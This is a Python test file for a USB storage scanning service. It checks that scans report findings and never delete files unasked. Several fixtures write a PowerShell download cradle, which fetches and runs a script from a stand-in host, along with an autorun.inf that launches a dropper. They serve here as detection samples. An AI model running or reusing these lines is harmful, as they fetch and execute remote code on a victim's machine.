from pathlib import Path
from threading import Event, Thread
from uuid import UUID

import httpx

from usb_analyzer.core.database import EventStore
from usb_analyzer.core.events import DeviceEvent, EventSeverity
from usb_analyzer.policy.enforcement import MockDeviceBlocker
from usb_analyzer.policy.engine import PolicyEngine
from usb_analyzer.policy.models import PolicyMode
from usb_analyzer.policy.store import WhitelistStore
from usb_analyzer.storage_scanner.quarantine import QuarantineVault
from usb_analyzer.storage_scanner.scanner import (
    FLAG_RISKY_EXTENSION,
    FileFinding,
    ScanResult,
)
from usb_analyzer.storage_scanner.service import StorageScanService
from usb_analyzer.storage_scanner.signatures import SignatureEngine


class CollectingEventSink:
    def __init__(self) -> None:
        self.events: list[DeviceEvent] = []

    def add(self, event: DeviceEvent) -> DeviceEvent:
        self.events.append(event)
        return event


def test_scan_service_reports_completed_scan_and_findings() -> None:
    event_sink = CollectingEventSink()
    result = ScanResult(
        root="E:\\",
        files=[
            FileFinding(
                path="setup.exe",
                size=120,
                sha256="abc123",
                flags=(FLAG_RISKY_EXTENSION,),
            )
        ],
    )

    with StorageScanService(event_sink, scanner=lambda root: result) as service:
        service.schedule("usb:test", "E:\\")

    assert [event.event_type for event in event_sink.events] == [
        "scan.started",
        "scan.completed",
    ]
    completed = event_sink.events[-1]
    assert completed.severity is EventSeverity.WARNING
    assert completed.details["volume_path"] == "E:\\"
    assert completed.details["flagged"][0]["path"] == "setup.exe"


def test_scan_service_reports_clean_scan_as_info() -> None:
    event_sink = CollectingEventSink()
    result = ScanResult(root="E:\\")

    with StorageScanService(event_sink, scanner=lambda root: result) as service:
        service.schedule("usb:test", "E:\\")

    assert event_sink.events[-1].event_type == "scan.completed"
    assert event_sink.events[-1].severity is EventSeverity.INFO


def test_scan_service_reports_scan_errors() -> None:
    event_sink = CollectingEventSink()

    def missing_volume(root: str) -> ScanResult:
        raise FileNotFoundError(root)

    with StorageScanService(event_sink, scanner=missing_volume) as service:
        service.schedule("usb:test", "E:\\")

    failed = event_sink.events[-1]
    assert failed.event_type == "scan.failed"
    assert failed.severity is EventSeverity.WARNING
    assert failed.details["error_type"] == "FileNotFoundError"


def test_scan_service_retries_terminal_event_delivery() -> None:
    class TemporarilyUnavailableSink(CollectingEventSink):
        attempts = 0

        def add(self, event: DeviceEvent) -> DeviceEvent:
            if event.event_type == "scan.completed":
                self.attempts += 1
                if self.attempts == 1:
                    raise httpx.ConnectError("temporary API outage")
            return super().add(event)

    event_sink = TemporarilyUnavailableSink()
    result = ScanResult(root="E:\\")

    with StorageScanService(event_sink, scanner=lambda root: result) as service:
        service.schedule("usb:test", "E:\\")

    assert event_sink.attempts == 2
    assert [event.event_type for event in event_sink.events] == [
        "scan.started",
        "scan.completed",
    ]


def test_scan_service_retry_is_safe_if_api_stored_event_before_disconnect(
    tmp_path: Path,
) -> None:
    event_store = EventStore(tmp_path / "events.db")

    class LostResponseSink:
        attempts = 0

        def add(self, event: DeviceEvent) -> DeviceEvent:
            accepted = event_store.add(event)
            if event.event_type == "scan.completed":
                self.attempts += 1
                if self.attempts == 1:
                    raise httpx.ConnectError("API response was lost")
            return accepted

    event_sink = LostResponseSink()
    result = ScanResult(root="E:\\")

    with StorageScanService(event_sink, scanner=lambda root: result) as service:
        service.schedule("usb:test", "E:\\")

    stored_events = event_store.list()
    assert event_sink.attempts == 2
    assert len(stored_events) == 2
    assert {event.event_type for event in stored_events} == {
        "scan.started",
        "scan.completed",
    }


def test_scan_service_runs_scan_outside_calling_thread() -> None:
    event_sink = CollectingEventSink()
    scan_started = Event()
    finish_scan = Event()

    def blocked_scanner(root: str) -> ScanResult:
        scan_started.set()
        if not finish_scan.wait(timeout=5):
            raise TimeoutError("test scan release was not signaled")
        return ScanResult(root=root)

    service = StorageScanService(event_sink, scanner=blocked_scanner)
    try:
        scheduling_thread = Thread(
            target=service.schedule,
            args=("usb:test", "E:\\"),
        )
        scheduling_thread.start()
        scheduling_thread.join(timeout=2)

        assert not scheduling_thread.is_alive()
        assert scan_started.wait(timeout=2)
        assert event_sink.events[0].event_type == "scan.started"
    finally:
        finish_scan.set()
        scheduling_thread.join(timeout=2)
        service.close()

    assert not scheduling_thread.is_alive()
    assert event_sink.events[-1].event_type == "scan.completed"


def test_storage_scan_service_never_deletes_malware_files_and_supports_explicit_quarantine(
    tmp_path: Path,
) -> None:
    usb_root = tmp_path / "usb_drive"
    usb_root.mkdir()

    # Use custom signature string + real YARA rules + benign action=allow file
    ps_dropper = usb_root / "cradle.ps1"
    ps_bytes = b"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://example.invalid/x.ps1')"
    ps_dropper.write_bytes(ps_bytes)

    autorun_file = usb_root / "autorun.inf"
    autorun_bytes = b"[AutoRun]\r\nopen=dropper.exe\r\n"
    autorun_file.write_bytes(autorun_bytes)

    risky_exe = usb_root / "dropper.exe"
    risky_bytes = b"MZ" + b"\x00" * 100
    risky_exe.write_bytes(risky_bytes)

    benign_cfg = usb_root / "config.ini"
    benign_bytes = b"[policy]\naction = allow\naction = run\n"
    benign_cfg.write_bytes(benign_bytes)

    # 1. ENFORCE mode scan MUST remain strictly read-only (zero automatic .unlink)
    sink_enforce = CollectingEventSink()
    blocker_enforce = MockDeviceBlocker()
    engine_enforce = PolicyEngine(
        store=WhitelistStore(tmp_path / "enforce.db"),
        blocker=blocker_enforce,
        mode=PolicyMode.ENFORCE,
    )
    with StorageScanService(sink_enforce, policy_engine=engine_enforce, max_workers=1) as service:
        service.schedule("USBSTOR\\DISK\\ENFORCE_TEST", str(usb_root))

    # Every file must remain untouched byte-for-byte on disk
    assert ps_dropper.read_bytes() == ps_bytes
    assert autorun_file.read_bytes() == autorun_bytes
    assert risky_exe.read_bytes() == risky_bytes
    assert benign_cfg.read_bytes() == benign_bytes

    completed = next(e for e in sink_enforce.events if e.event_type == "scan.completed")
    assert completed.severity is EventSeverity.CRITICAL
    assert completed.details["verdict"] == "DANGER"
    assert completed.details["deleted_threats"] == []
    assert completed.details["quarantined_threats"] == []
    assert set(completed.details["containment_recommended"]) >= {"autorun.inf", "cradle.ps1"}
    assert "config.ini" not in completed.details["containment_recommended"]
    UUID(completed.details["scan_id"])
    assert completed.details["rule_set_version"] == SignatureEngine().rule_set_version
    assert "USBSTOR\\DISK\\ENFORCE_TEST" in blocker_enforce.blocked_devices

    # 2. AUDIT_ONLY mode scan MUST neither delete files nor block ports
    sink_audit = CollectingEventSink()
    blocker_audit = MockDeviceBlocker()
    engine_audit = PolicyEngine(
        store=WhitelistStore(tmp_path / "audit.db"),
        blocker=blocker_audit,
        mode=PolicyMode.AUDIT_ONLY,
    )
    with StorageScanService(sink_audit, policy_engine=engine_audit, max_workers=1) as service:
        service.schedule("USBSTOR\\DISK\\AUDIT_TEST", str(usb_root))

    assert ps_dropper.read_bytes() == ps_bytes
    assert autorun_file.read_bytes() == autorun_bytes
    assert blocker_audit.blocked_devices == []
    assert not any(e.event_type == "device.blocked" for e in sink_audit.events)

    # 3. Containment happens ONLY when explicitly invoked via QuarantineVault
    vault = QuarantineVault(tmp_path / "vault", tmp_path / "vault.db")
    record = vault.quarantine_file(
        ps_dropper,
        allowed_roots=[usb_root],
        device_id="USBSTOR\\DISK\\ENFORCE_TEST",
        reason="Operator approved containment",
        classification="confirmed_malicious",
        policy_mode=PolicyMode.ENFORCE,
    )
    assert not ps_dropper.exists()
    assert Path(record.quarantine_path).is_file()
    assert autorun_file.read_bytes() == autorun_bytes
    assert benign_cfg.read_bytes() == benign_bytes


def test_storage_scan_service_mock_eicar_result_remains_non_destructive(tmp_path: Path) -> None:
    malware_file = tmp_path / "eicar.com"
    simulated_bytes = b"SIMULATED_EICAR_ARTIFACT_FOR_READ_ONLY_SERVICE_TEST"
    malware_file.write_bytes(simulated_bytes)

    event_sink = CollectingEventSink()
    result = ScanResult(
        root=str(tmp_path),
        files=[
            FileFinding(
                path="eicar.com",
                size=len(simulated_bytes),
                sha256="275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
                flags=("eicar_test_file",),
                classification="confirmed_malicious",
                confidence="high",
            )
        ],
    )

    with StorageScanService(event_sink, scanner=lambda root: result) as service:
        service.schedule("usb:test_drive", str(tmp_path))

    assert malware_file.exists()
    assert malware_file.read_bytes() == simulated_bytes
    completed = next(e for e in event_sink.events if e.event_type == "scan.completed")
    assert completed.severity is EventSeverity.CRITICAL
    assert completed.details["verdict"] == "DANGER"
    assert completed.details["deleted_threats"] == []
    assert completed.details["quarantined_threats"] == []
    assert completed.details["containment_recommended"] == ["eicar.com"]
    assert "deleted" not in completed.details["action_taken"].lower()


def test_storage_scan_service_detects_newly_introduced_nested_file(tmp_path: Path) -> None:
    import time

    (tmp_path / "readme.txt").write_text("Safe baseline file", encoding="utf-8")
    sub = tmp_path / "nested"
    sub.mkdir()

    event_sink = CollectingEventSink()
    with StorageScanService(event_sink) as service:
        service.check_and_reschedule("usb:drive_1", str(tmp_path))
        # Backdate scan timer slightly so the immediate incremental check passes cooldown
        service._last_scan_times[str(tmp_path).casefold()] = time.monotonic() - 3.0

        # Introduce a new disguised high-entropy binary inside a nested subfolder
        dropped = sub / "dropper.bin"
        dropped.write_bytes(bytes(range(256)) * 12)
        service.check_and_reschedule("usb:drive_1", str(tmp_path))

    completed = [e for e in event_sink.events if e.event_type == "scan.completed"][-1]
    assert completed.severity is EventSeverity.WARNING
    assert completed.details["new_files"] == ["nested/dropper.bin"]
    assert completed.details["new_files_count"] == 1
    assert completed.details["max_risk_score"] >= 25
    by_path = {f["path"]: f for f in completed.details["file_analyses"]}
    assert by_path["nested/dropper.bin"]["change_status"] == "new"
    assert by_path["readme.txt"]["change_status"] == "existing"


def test_storage_scan_unprivileged_block_message_does_not_claim_port_isolated(tmp_path: Path) -> None:
    from usb_analyzer.policy.engine import PolicyEngine
    from usb_analyzer.policy.models import PolicyMode
    from usb_analyzer.policy.store import WhitelistStore

    class DeniedBlocker:
        def disable_device(self, device_id: str):
            return False, "Access is denied"

        def enable_device(self, device_id: str):
            return False, "Access is denied"

    bad_ps = tmp_path / "cradle.ps1"
    bad_ps.write_text("Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/p.ps1')", encoding="utf-8")

    sink = CollectingEventSink()
    engine = PolicyEngine(store=WhitelistStore(tmp_path / "p.db"), blocker=DeniedBlocker(), mode=PolicyMode.ENFORCE)
    service = StorageScanService(sink, policy_engine=engine, max_workers=1)
    try:
        service._scan("USBSTOR\\DISK&TEST\\001", str(tmp_path))
    finally:
        service.close()

    block_ev = next(e for e in sink.events if e.event_type == "device.blocked")
    summary = block_ev.details["summary"]
    assert "run as Administrator to disable hardware port" in summary
    assert "port isolated" not in summary.lower()


def test_storage_scan_service_async_reschedule_is_non_blocking(tmp_path: Path) -> None:
    import time

    (tmp_path / "baseline.txt").write_text("clean", encoding="utf-8")
    sink = CollectingEventSink()
    with StorageScanService(sink) as service:
        service.check_and_reschedule_async("usb:async_test", str(tmp_path))
        deadline = time.monotonic() + 2.0
        while str(tmp_path).casefold() not in service._volume_manifests and time.monotonic() < deadline:
            time.sleep(0.01)
        assert str(tmp_path).casefold() in service._volume_manifests


def test_excluded_only_scan_with_zero_files_never_emits_safe(tmp_path: Path) -> None:
    from usb_analyzer.core.contracts import ScanClassification
    from usb_analyzer.storage_scanner import service as service_mod

    assert ScanClassification.EXCLUDED.value not in service_mod._SAFE_AGGREGATES

    svi = tmp_path / "System Volume Information"
    svi.mkdir()
    (svi / "evil.ps1").write_text(
        "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/x.ps1')",
        encoding="utf-8",
    )

    sink = CollectingEventSink()
    with StorageScanService(sink, max_workers=1) as service:
        service.schedule("usb:svi_only", str(tmp_path))

    completed = next(e for e in sink.events if e.event_type == "scan.completed")
    assert completed.severity is EventSeverity.WARNING
    assert completed.details["files_scanned"] == 0
    assert completed.details["excluded_count"] == 1
    assert completed.details["verdict"] == "WARNING"
    assert completed.details["verdict"] != "SAFE"
    assert completed.details["action_taken"] != "Verified Clean"
    assert completed.details["scan_complete"] is False


def test_excluded_dir_plus_clean_file_reflects_partial_coverage_not_safe(tmp_path: Path) -> None:
    svi = tmp_path / "System Volume Information"
    svi.mkdir()
    (svi / "evil.ps1").write_text("Write-Output 'hidden'", encoding="utf-8")
    (tmp_path / "readme.txt").write_text("harmless text", encoding="utf-8")

    sink = CollectingEventSink()
    with StorageScanService(sink, max_workers=1) as service:
        service.schedule("usb:svi_plus_clean", str(tmp_path))

    completed = next(e for e in sink.events if e.event_type == "scan.completed")
    assert completed.severity is EventSeverity.WARNING
    assert completed.details["files_scanned"] == 1
    assert completed.details["excluded_count"] == 1
    assert completed.details["verdict"] == "WARNING"
    assert completed.details["action_taken"] != "Verified Clean"
    assert "excluded" in completed.details["summary"].lower()


